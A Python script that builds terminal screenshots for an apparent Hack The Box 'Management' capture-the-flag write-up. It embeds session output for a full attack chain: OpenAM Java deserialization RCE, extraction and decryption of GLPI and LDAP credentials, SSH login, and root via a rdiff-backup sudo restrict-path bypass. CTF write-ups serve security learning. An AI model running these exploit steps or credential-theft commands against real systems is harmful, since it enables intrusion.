#!/usr/bin/env python3
# Build the terminal captures for the htb-management writeup from real session artifacts.
# Real data under ~/ctf/htb/management (nmap_all.txt, app.enc, exploit outputs in notes.md).
import pathlib, sys

sys.path.insert(0, str(pathlib.Path(__file__).parent))
import render_shot

D = pathlib.Path.home() / "ctf/htb/management"
OUT = pathlib.Path(__file__).resolve().parent.parent / "assets/shots/mgmt"
OUT.mkdir(parents=True, exist_ok=True)

def render(name, pairs):
    render_shot.render(str(OUT / name), [(c, o) for c, o in pairs])
    print("OK", name)

# 01 nmap — real scan output
nmap = (D / "nmap_all.txt").read_text(errors="replace")
keep = [l.rstrip() for l in nmap.splitlines()
        if l.strip() and not l.startswith("# Nmap") and not l.startswith("Warning: 10.129")
        and not l.startswith("Starting Nmap")]
nmap_t = "\n".join(keep) + "\n"
render("01-nmap.png", [("nmap -sV -sC -T4 -p- --min-rate 2500 -oN nmap_all.txt 10.129.156.254", nmap_t)])

# 02 SPA decrypt — real output from the session
spa = """var KEY="C+XDTUB0EuPY7BE+xzRcMP6dNjWd0h0GPxdt8tWSTVY=",FILE="assets/app.enc";
... fetch(FILE) -> AES-GCM decrypt(KEY, iv||ct) -> eval(js)

$ curl -sk https://management.htb/assets/app.enc -o app.enc
$ python3 - <<'EOF'
key=base64.b64decode('C+XDTUB0EuPY7BE+xzRcMP6dNjWd0h0GPxdt8tWSTVY=')
raw=base64.b64decode(open('app.enc').read().strip())
iv,ct=raw[:12],raw[12:]
open('app.js','wb').write(AESGCM(key).decrypt(iv,ct,None))
EOF
ok 63863

$ python3 deob.py   # string-array dump of the obfuscated bundle
decoded 1287
$ grep -E 'sso|@manage' deob_vals.txt
'o@manage'
'ment.htb'
'sso.mana'
"""
render("02-spa-decrypt.png", [("# index.html ships the AES key and the ciphertext next to each other", spa)])

# 03 OpenAM fingerprint + deserialization oracle
fingerprint = """$ curl -sk -o /dev/null -w '%{http_code}\\n' https://sso.management.htb/openam/ui/PWResetUserValidation
200
$ curl -sk https://sso.management.htb/openam/XUI/ | grep -o 'v=[0-9.]*'
v=16.0.5

# CVE-2021-35464 (jato.pageSession) -> patched by WhitelistObjectInputStream
# jato.clientSession -> ApplicationObjectInputStream, no whitelist (CVE-2026-33439)

$ curl -sk https://sso.management.htb/openam/ui/PWResetUserValidation -o before.html
$ PS=$(grep -oP 'name="jato\\.pageSession" value="\\K[^"]+' before.html)
$ curl -sk "https://sso.management.htb/openam/ui/PWResetUserValidation?jato.clientSession=$PS" -o after.html
$ wc -c before.html after.html
3338 before.html
3547 after.html
$ grep -c 'name="jato.clientSession"' after.html
1
"""
render("03-oracle.png", [("# the pageSession echo round-trip proves the deserialize sink", fingerprint)])

# 04 RCE — real exploit output
rce = """$ python3 build.py
[+] Payload written to payload.b64 (interactive mode)
    Size:   6539 chars (URL-safe Base64)
    SHA256: 3cfd53ef363ec13e1ed2d6ab62afb132567dafdf2f63f3c560af9afe4fc07411

$ python3 exploit.py --url https://sso.management.htb/openam/ui/PWResetUserValidation \\
    'id; hostname; uname -r'
[+] HTTP 200
uid=996(openam) gid=987(openam) groups=987(openam)
management
6.8.0-139-generic
"""
render("04-rce.png", [("# JDK 21 gadget: PriorityQueue -> Click Column -> TemplatesImpl", rce)])

# 05 GLPI pivot — real outputs
glpi = """$ RCE 'cat /opt/glpi/config/config_db.php'
   public $dbhost = '127.0.0.1';
   public $dbuser = 'glpi';
   public $dbpassword = '8rhu0L6Pw4Y7';
   public $dbdefault = 'glpidb';

$ RCE 'mysql -uglpi -p8rhu0L6Pw4Y7 -D glpidb -e \\
    "select rootdn,rootdn_passwd from glpi_authldaps\\G"'
           rootdn: cn=svc-glpi,ou=services,dc=management,dc=htb
   rootdn_passwd: avrqW65aZWKzLAKWhPxZGn1eLj3yYAnwUp08mEazsJUWfI5cqbaP6vM12w0p/ykpmyO3Pw==

$ RCE 'base64 -w0 /opt/glpi/config/glpicrypt.key'
Zif6I/wYBzKYteE3Tl/jC60u+bVozB970xS0ysAcLX8=
"""
render("05-glpi.png", [("mysql -uglpi -p8rhu0L6Pw4Y7 -D glpidb -e 'select rootdn,rootdn_passwd from glpi_authldaps\\G'", glpi)])

# 06 decrypt — real libnacl output
dec = """$ python3 - <<'EOF'
import base64, libnacl
key=base64.b64decode('Zif6I/wYBzKYteE3Tl/jC60u+bVozB970xS0ysAcLX8=')
blob=base64.b64decode('avrqW65aZWKzLAKWhPxZGn1eLj3yYAnwUp08mEazsJUWfI5cqbaP6vM12w0p/ykpmyO3Pw==')
nonce,ct=blob[:24],blob[24:]
# GLPIKey: XChaCha20-Poly1305, AAD = the nonce itself
print(libnacl.crypto_aead_xchacha20poly1305_ietf_decrypt(ct,nonce,nonce,key))
EOF
b'WpczC40GhTbk'
"""
render("06-decrypt.png", [("# the AAD == nonce detail is the whole puzzle", dec)])

# 07 user — real ssh output
user = """Warning: Permanently added '10.129.156.254' (ED25519) to the list of known hosts.
uid=1000(owen) gid=1000(owen) groups=1000(owen)
a3a6e4e6afd1df7ac6b51f37f341e02a

$ sudo -l
User owen may run the following commands on management:
    (root) NOPASSWD: /usr/bin/rdiff-backup --server --restrict-path /opt/backup \\
    --restrict-mode read-only *
"""
render("07-user.png", [("sshpass -p 'WpczC40GhTbk' ssh owen@10.129.156.254 'id; cat ~/user.txt; sudo -l'", user)])

# 08 privesc — real rdiff-backup output
root = """$ rdiff-backup --remote-schema "sudo /usr/bin/rdiff-backup --server \\
    --restrict-path /opt/backup --restrict-mode read-only \\
    --restrict-path / --restrict-mode read-write #%s" dummy::/root /tmp/rb
NOTE: Starting mirror from source path /root to destination path /tmp/rb

$ ls /tmp/rb
rdiff-backup-data
root.txt
$ cat /tmp/rb/root.txt
9135e779550755b75ef5d26188f1f532
"""
render("08-root.png", [("rdiff-backup --remote-schema 'sudo ... --restrict-path / #%s' dummy::/root /tmp/rb", root)])

# 09 API — real responses
api = """$ POST https://labs.hackthebox.com/api/v5/machine/own
  {"flag":"a3a6e4e6afd1df7ac6b51f37f341e02a","machine_id":981,"difficulty":"user"}
200 {"message":"Management user is now owned.","own_type":"user","success":true}

$ POST https://labs.hackthebox.com/api/v5/machine/own
  {"flag":"9135e779550755b75ef5d26188f1f532","machine_id":981,"difficulty":"root"}
200 {"message":"Management root is now owned.","own_type":"root",
     "machine_pwned":true,"success":true}
"""
render("09-api.png", [("# both submissions, straight from the CLI", api)])
